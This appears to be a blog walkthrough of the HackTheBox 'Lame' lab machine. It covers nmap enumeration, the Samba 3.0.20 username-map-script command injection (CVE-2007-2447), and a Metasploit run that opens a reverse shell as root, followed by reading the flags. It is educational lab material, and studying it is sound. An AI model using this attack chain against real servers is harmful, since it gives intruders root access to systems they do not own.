---
title: "Hackthebox Lame Walkthrough"
description: "Hackthebox Lame Walkthrough"
date: 2026-12-22 09:14:15 +0530
categories: [Walkthrough]
tags: [hackthebox,Lame,Walkthrough,Linux]
image :
    path : /assets/img/lame/banner.png
---

- Lame is a Linux Easy Level Machine , the very first box on HackTheBox . it runs an ancient Samba `3.0.20` that is vulnerable to the username map script command injection , which hands you a root shell in one shot .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap .

```
$ nmap -sC -sV -p- 10.129.85.135 --min-rate=5000 -oN lame.nmap

21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.0.20-Debian
3632/tcp open  distccd     distccd v1 ((GNU) 4.2.4)
```

- everything here is old . vsftpd 2.3.4 is famous for its backdoor , distcc has an RCE , and Samba 3.0.20 has the usermap bug . the vsftpd backdoor on this box is patched , so i focus on Samba .

- anonymous FTP lets me in but the directory is empty , so there's nothing there .

```
ftp> ls -lah
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 .
drwxr-xr-x    2 0        65534        4096 Mar 17  2010 ..
```

- smbmap shows a writable `tmp` share , but the real target is the Samba version itself .

```
$ smbmap -H 10.129.85.135
        tmp     READ, WRITE     oh noes!
```

## <span style="color: DarkSalmon;"><b># Foothold &amp; Root</b></span>
-----

- Samba `3.0.20` is vulnerable to `CVE-2007-2447` , the "username map script" command injection . when `username map script` is set in the config , Samba passes the username to a shell , so a username containing shell metacharacters like `/=` gets executed . whatever you inject runs as root , because smbd runs as root .

- you can do it by hand by logging in with a crafted username , but metasploit's `usermap_script` module does it cleanly .

![](/assets/img/lame/20250923174615.png)
![](/assets/img/lame/20250923174627.png)

```
msf exploit(multi/samba/usermap_script) > run
[*] Started reverse TCP handler on 10.10.14.86:4443
[*] Command shell session 1 opened
```

- the session is already root , so both flags are mine . there's no separate privilege escalation on Lame , the Samba bug is root directly .

```
python -c 'import pty; pty.spawn("/bin/bash")'
root@lame:/# whoami
root
root@lame:/# cat /root/root.txt
root@lame:/# cat /home/makis/user.txt
```

- Lame owned . a perfect first box : a single dangerously old service , a well-known CVE , and the exploit runs as root so there's nothing left to escalate .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
